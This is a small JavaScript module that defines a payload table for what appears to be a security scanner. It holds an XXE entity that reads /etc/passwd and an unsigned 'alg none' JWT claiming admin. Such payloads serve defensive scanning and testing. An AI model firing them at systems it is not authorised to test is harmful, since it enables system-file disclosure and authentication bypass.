// Active-check payload table for a scanner. Set AGENTIC_SECURITY_NO_PROBES=1
// to skip the probes. The table is data; nothing here sends a request.
const PROBES = {
  "XXE": [
    {t:"File Read", p:'<!ENTITY xxe SYSTEM "file:///etc/passwd">&xxe;'},
  ],
  "JWT Algorithm Confusion": [
    {t:"Alg None", p:"eyJhbGciOiJub25lIn0.eyJzdWIiOiJhZG1pbiJ9."},
  ],
};

module.exports = { PROBES };
